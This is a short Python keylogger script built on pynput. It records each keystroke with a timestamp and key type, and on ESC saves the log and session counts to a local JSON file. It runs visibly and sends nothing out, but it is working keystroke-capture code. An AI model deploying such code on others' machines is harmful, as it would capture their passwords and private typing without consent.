import pynput
from pynput.keyboard import Key, Listener
import json
import os
from datetime import datetime

# Initialize session start time
start_time = datetime.now()

keylog_data = {
  "session_info": {
    "start_time": f"at {start_time.strftime('%H:%M:%S')} | on {start_time.strftime('%Y-%m-%d')}",
    "end_time": None,
    "total_keys": 0,
    "special_keys": 0,
    "regular_keys": 0,
    "duration_seconds": None
  },
  "keystrokes": []
}

def on_press(key):
  """Callback function that runs when a key is pressed"""
  global keylog_data
  timestamp = datetime.now().isoformat()
  # Determine whether the key is a regular char or a special key
  try:
    k = key.char
    key_type = "regular" if k is not None else "special"
  except AttributeError:
    k = str(key)
    key_type = "special"

  keylog_data["keystrokes"].append({
    "time": timestamp,
    "key": k,
    "type": key_type
  })

  keylog_data["session_info"]["total_keys"] += 1
  if key_type == "regular":
    keylog_data["session_info"]["regular_keys"] += 1
  else:
    keylog_data["session_info"]["special_keys"] += 1

def on_release(key):
  """Callback function that runs when a key is released"""
  global keylog_data, start_time
  # Stop and save when ESC is released
  if key == Key.esc:
    end_time = datetime.now()
    duration = (end_time - start_time).total_seconds()
    keylog_data["session_info"]["end_time"] = f"at {end_time.strftime('%H:%M:%S')} | on {end_time.strftime('%Y-%m-%d')}"
    keylog_data["session_info"]["duration_seconds"] = duration

    filename = f"keylog_{start_time.strftime('%Y%m%d_%H%M%S')}.json"
    try:
      with open(filename, "w", encoding="utf-8") as f:
        json.dump(keylog_data, f, indent=2)
      print(f"Keylog saved to {os.path.abspath(filename)}")
    except Exception as e:
      print(f"Failed to save keylog: {e}")

    # Stop listener
    return False


if __name__ == "__main__":
  with Listener(on_press=on_press, on_release=on_release) as listener:
    print("Keylogger running. Press ESC to stop and save.")
    listener.join()